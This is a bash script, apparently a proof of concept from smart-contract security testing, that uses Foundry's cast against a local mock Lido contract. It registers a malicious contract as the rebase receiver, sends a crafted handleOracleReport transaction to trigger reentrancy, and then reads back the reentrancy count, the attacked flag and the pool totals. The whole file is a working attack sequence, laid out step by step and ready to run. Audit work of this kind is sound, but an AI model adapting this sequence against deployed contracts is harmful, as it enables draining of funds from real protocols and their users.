#!/bin/bash

# Reordered Attack Command Sequence
# Logical flow: Deploy -> Configure -> Attack -> Verify

# Contract addresses
MOCK_LIDO="0x5FbDB2315678afecb367f032d93F642f64180aa3"
MALICIOUS="0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512"
ORIGIN="0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"
RPC_URL="http://127.0.0.1:8545"

echo "=========================================="
echo "STEP 1: Set Malicious Contract as Receiver"
echo "=========================================="
cast send $MOCK_LIDO \
  "setPostTokenRebaseReceiver(address)" \
  $MALICIOUS \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN \
  2>&1

echo ""
echo "=========================================="
echo "STEP 2: Generate Attack Calldata"
echo "=========================================="
CALLDATA=$(cast calldata \
  "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
  $(date +%s) 86400 1000 9000000000000000000000 0 0 0 0 \
  7082000000000000000000000 8633000000000000000000000)

echo "Timestamp: $(date +%s)"
echo "Calldata: $CALLDATA"

echo ""
echo "=========================================="
echo "STEP 3: Execute Attack Transaction"
echo "=========================================="
cast send $MOCK_LIDO \
  "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
  $(date +%s) 86400 1000 9000000000000000000000 0 0 0 0 \
  7082000000000000000000000 8633000000000000000000000 \
  --rpc-url $RPC_URL \
  --unlocked \
  --from $ORIGIN \
  2>&1

echo ""
echo "=========================================="
echo "STEP 4: Verify Attack Results"
echo "=========================================="

echo "Checking reentrancy count..."
cast call $MALICIOUS "reentrancyCount()" --rpc-url $RPC_URL

echo ""
echo "Checking attacked flag..."
cast call $MALICIOUS "attacked()" --rpc-url $RPC_URL

echo ""
echo "Checking total pooled ether..."
cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL

echo ""
echo "Checking total shares..."
cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL

echo ""
echo "=========================================="
echo "Attack Complete"
echo "=========================================="

